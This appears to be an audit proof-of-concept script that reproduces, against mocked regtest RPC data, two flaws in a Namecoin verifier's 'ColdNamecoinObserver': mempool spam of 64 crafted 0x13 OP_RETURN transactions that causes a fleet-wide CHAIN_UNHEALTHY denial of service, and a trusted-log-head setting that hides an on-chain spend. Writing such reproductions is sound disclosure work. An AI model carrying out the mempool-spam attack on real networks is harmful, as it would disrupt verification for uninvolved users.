#!/usr/bin/env python3
"""
PoC 07 (HIGHs): ColdNamecoinObserver Remote Unauthenticated Mempool 0x13 Global DoS
and Multi-Log `trusted_log_heads` Blind Spot.

Reproduces live against `tools/nc_rpc_adapter.py`:
  7A. Unauthenticated Mempool 0x13 Global DoS (`nc_rpc_adapter.py:1790, 1972-2037, 2156`):
      64 unconfirmed public mempool transactions from an unprivileged stranger (owning zero
      victim keys/names), each carrying an 82B `0x13` OP_RETURN pointing to an arbitrary
      existing confirmed `NAME_FIRSTUPDATE`, exhaust `max_hint_names` (64) on EVERY
      unrelated victim's `build_chain_view()` call -> `node_reachable = False` -> global
      `CHAIN_UNHEALTHY` across the entire verifier fleet!
  7B. Multi-Log `trusted_log_heads` Blind Spot (`nc_rpc_adapter.py:418-426, 1883-1893`):
      Supplying a warm `trusted_log_head` for Log A skips `log_genesis_outpoints` globally,
      silently missing an on-chain spend on unrelated cold Log B's `genesis_seal_outpoint`.
"""

from __future__ import annotations

import hashlib
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import nc_rpc_adapter as nca  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402


def _h(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def poc_7a_remote_mempool_0x13_global_dos() -> None:
    print("=== PoC 7A: ColdNamecoinObserver Remote Unauthenticated Mempool 0x13 Global DoS ===")
    sk = sl.deterministic_privkey("poc7a-k")
    cpk = sl.compressed_pubkey(sk)
    spk = sl.compile_script_policy({"kind": "key", "pk": cpk})[0]
    b0 = _h("blk-0")
    b100 = _h("blk-100")
    b200 = _h("blk-200")

    txs = {}
    name_hist = {}
    # Victim name id/victim (completely unrelated to attacker!)
    vic_fu = _h("victim-fu")
    txs[vic_fu] = {
        "txid": vic_fu, "blockhash": b100, "confirmations": 101, "vin": [],
        "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk, name=b"id/victim", rand=b"\x01" * 20, value=b"{}").hex()}}],
    }
    name_hist["id/victim"] = [{"txid": vic_fu, "vout": 0, "height": 100}]

    # 64 arbitrary existing public confirmed names + 64 unconfirmed attacker spam txs in mempool!
    mempool_ids = []
    for i in range(64):
        nm = f"id/public-noise-{i}"
        fu_i = _h(f"noise-fu-{i}")
        txs[fu_i] = {
            "txid": fu_i, "blockhash": b100, "confirmations": 101, "vin": [],
            "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk, name=nm.encode(), rand=bytes([i]) * 20, value=b"{}").hex()}}],
        }
        name_hist[nm] = [{"txid": fu_i, "vout": 0, "height": 100}]
        spam_i = _h(f"attacker-mempool-spam-{i}")
        opret_i = sl.encode_opreturn(0x13, "aa" * 32, b2_reg_txid_hex=fu_i, b2_reg_vout=0, delay_blocks=144).hex()
        txs[spam_i] = {
            "txid": spam_i, "vin": [],
            "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": opret_i}}],
        }
        mempool_ids.append(spam_i)

    def _rpc(m: str, *a):
        if m == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 200, "headers": 200, "bestblockhash": b200, "mediantime": 1800000000, "initialblockdownload": False}
        if m == "getblockhash":
            return {0: b0, 100: b100, 200: b200}[a[0]]
        if m == "getblockheader":
            h = {b0: 0, b100: 100, b200: 200}[a[0]]
            return {"height": h, "hash": a[0], "time": 1800000000 + h, "mediantime": 1800000000 + h, "confirmations": 201 - h}
        if m == "getindexinfo":
            return {"txindex": {"synced": True}}
        if m == "getrawmempool":
            return list(mempool_ids)
        if m == "getrawtransaction":
            return txs[a[0]]
        if m == "name_history":
            return name_hist[a[0]]
        raise RuntimeError(f"unexpected {m} {a}")

    obs = nca.ColdNamecoinObserver(_rpc, [("peer-1", _rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv = obs.build_chain_view(extra_names=["id/victim"])
    v = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=b0)
    obs_err = v.check_chain_observation(sv.ChainView(cv))

    print(f"  Victim requested : ['id/victim']")
    print(f"  Names discovered : {len(cv['names'])} (polluted by 64 unconfirmed stranger mempool 0x13 txs!)")
    print(f"  node_reachable   : {cv['node_reachable']}")
    print(f"  Tier1Verifier    : {obs_err}")
    assert cv["node_reachable"] is False and obs_err == "CHAIN_UNHEALTHY"
    print("  CONFIRMED: 64 unauthenticated mempool 0x13 txs cause global CHAIN_UNHEALTHY DoS on every victim!\n")


def poc_7b_multi_log_trusted_log_heads_blind_spot() -> None:
    print("=== PoC 7B: ColdNamecoinObserver Multi-Log trusted_log_heads Blind Spot ===")
    sk = sl.deterministic_privkey("poc7b-k")
    cpk = sl.compressed_pubkey(sk)
    spk = sl.compile_script_policy({"kind": "key", "pk": cpk})[0].hex()
    b0 = _h("b7b-0")
    b100 = _h("b7b-100")
    b101 = _h("b7b-101")
    b102 = _h("b7b-102")
    op14_a = sl.encode_opreturn(0x14, "11" * 32).hex()
    op14_b = sl.encode_opreturn(0x14, "22" * 32).hex()

    tx_a_head = _h("log-a-warm-head")
    tx_b_gen = _h("log-b-cold-genesis")
    tx_b_spend = _h("log-b-onchain-spend")

    txs = {
        tx_a_head: {
            "txid": tx_a_head, "blockhash": b100, "confirmations": 3, "vin": [],
            "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": op14_a}}, {"n": 1, "scriptPubKey": {"hex": spk}}],
        },
        tx_b_gen: {
            "txid": tx_b_gen, "blockhash": b100, "confirmations": 3, "vin": [],
            "vout": [{"n": 0, "scriptPubKey": {"hex": spk}}],
        },
        tx_b_spend: {
            "txid": tx_b_spend, "blockhash": b101, "confirmations": 2,
            "vin": [{"txid": tx_b_gen, "vout": 0}],
            "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": op14_b}}, {"n": 1, "scriptPubKey": {"hex": spk}}],
        },
    }
    blocks = {
        b100: {"hash": b100, "height": 100, "tx": [txs[tx_a_head], txs[tx_b_gen]]},
        b101: {"hash": b101, "height": 101, "tx": [txs[tx_b_spend]]},
        b102: {"hash": b102, "height": 102, "tx": []},
    }

    def _rpc(m: str, *a):
        if m == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 102, "headers": 102, "bestblockhash": b102, "mediantime": 1800000000, "initialblockdownload": False}
        if m == "getblockhash":
            return {0: b0, 100: b100, 101: b101, 102: b102}[a[0]]
        if m == "getblockheader":
            h = {b0: 0, b100: 100, b101: 101, b102: 102}[a[0]]
            return {"height": h, "hash": a[0], "time": 1800000000 + h, "mediantime": 1800000000 + h, "confirmations": 103 - h}
        if m == "getblock":
            return blocks[a[0]]
        if m == "getindexinfo":
            return {"txindex": {"synced": True}}
        if m == "getrawmempool":
            return []
        if m == "getrawtransaction":
            return txs[a[0]]
        if m == "gettxout":
            tid, vn = a[0], a[1]
            if tid == tx_b_gen and vn == 0:
                return None  # SPENT on chain by tx_b_spend!
            return {"confirmations": 2, "scriptPubKey": {"hex": spk}}
        if m == "gettxspendingprevout":
            return []
        raise RuntimeError(f"unexpected {m} {a}")

    wire_objs = [{"genesis_seal_outpoint": {"txid": tx_b_gen, "vout": 0}}]
    obs1 = nca.ColdNamecoinObserver(_rpc, [("peer-1", _rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_cold = obs1.build_chain_view(wire_objects=wire_objs)
    obs2 = nca.ColdNamecoinObserver(_rpc, [("peer-1", _rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_mixed = obs2.build_chain_view(wire_objects=wire_objs, trusted_log_heads=[tx_a_head])

    cold_spender = cv_cold["txs"][tx_b_gen]["outputs"]["0"].get("spent_by_txid")
    mixed_spender = cv_mixed["txs"][tx_b_gen]["outputs"]["0"].get("spent_by_txid")
    print(f"  Cold (trusted_log_heads=None)       : Log B genesis spent_by_txid = {cold_spender}")
    print(f"  Mixed (trusted_log_heads=[Log A])   : Log B genesis spent_by_txid = {mixed_spender} (tx_b_spend in txs: {tx_b_spend in cv_mixed['txs']})")
    assert cold_spender == tx_b_spend
    assert mixed_spender is None and tx_b_spend not in cv_mixed["txs"]
    print("  CONFIRMED: Passing warm trusted_log_head for Log A silently blinds cold spend discovery for Log B!")


if __name__ == "__main__":
    poc_7a_remote_mempool_0x13_global_dos()
    poc_7b_multi_log_trusted_log_heads_blind_spot()
    print("\nALL PoC 07 CHECKS CONFIRMED.")
